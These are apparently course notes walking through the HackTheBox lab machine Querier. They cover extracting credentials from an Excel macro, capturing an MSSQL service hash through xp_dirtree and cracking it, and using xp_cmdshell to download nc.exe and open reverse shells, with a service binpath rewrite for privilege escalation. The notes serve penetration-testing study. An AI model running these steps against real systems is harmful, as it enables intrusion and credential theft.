On machine Querier - HackTheBox
Hardest box ever in the course
not a joke

Capturing MSSQL Credentials - [https://medium.com/@markmotig/how-to-capture-mssql-credentials-with-xp-dirtree-smbserver-py-5c29d852f478](https://medium.com/@markmotig/how-to-capture-mssql-credentials-with-xp-dirtree-smbserver-py-5c29d852f478)


## Gaining Access
- nmap
- 1433 is open means mssql db is hosted: this is interesting
- smbclient -L \\\\\\\\ip\\\\
- ![[Pasted image 20250506075535.png]]
- Reports is something new
- smbclient -L \\\\\\\\ip\\\\Reports
- ls
- get currency file
- exit
- binwalk Currency\ Volume\ Report.xlsm
- you can view the xls file now
- binwalk --help
- binwalk -e Currency\ Volume\ Report.xlsm
- ls
- cd currency extracted
- ls
- cd xl/
- ls
- explore
- cat vbaproject.bin
- we can see credentials 
- ![[Pasted image 20250506075936.png]]
- copy the password and paste it in a file
- cd ~
- mssqlclient.py --help (from impacket)
- mssqlclient.py QUERIER/reporting:'password'@ip -windows-auth
- connected to a sql server
- common method is:
- enable_xp_cmdshell
- but here permission denied
- new tab
- mkdir share
- smbserver.py -smb2support share share/
- on sql
- exec xp_dirtree '\\\\ip\share\\\', 1,1
- hash recieved on smbserver 
- refer the article it explains same
- copy the hash and save it in a file password.txt
- john --help
- john --format=netntlmv2 password.txt --wordlist=rockyou.txt 
- can also try hashcat
- password recieved for service account
- kill sql session
- mssqlclient.py QUERIER/mssql-svc:'password'@ip -windows-auth
- enable_xp_cmdshell
- xp_cmdshell dir c:\
- host nc.exe via python server
- in sql
- xp_cmdshell powershell -c Invoke-WebRequest "http://ip/nc.exe" -OutFile "C:\Reports\nc.exe
- nc -nvlp 4444
- xp_cmdshell C:\Reports\nc.exe kaliip 4444 -e cmd.exe
- shell recieved
- whoami


## Exploitation
- cd c:\Reports
- send powerup.ps1 file to windows
- and run it
- it only finds a vulnerable service
- sc qc service name
- sc config service_name binpath="C:\Reports\nc.exe ip 5555 -e cmd.exe"
- sc qc service_name
- sc stop service_name
- nc -nvlp 5555
- sc start sevice_name
- shell recieved


## Extra
- there is gpp password stored in this machine
- you can explore tools on the google and try exploiting via that
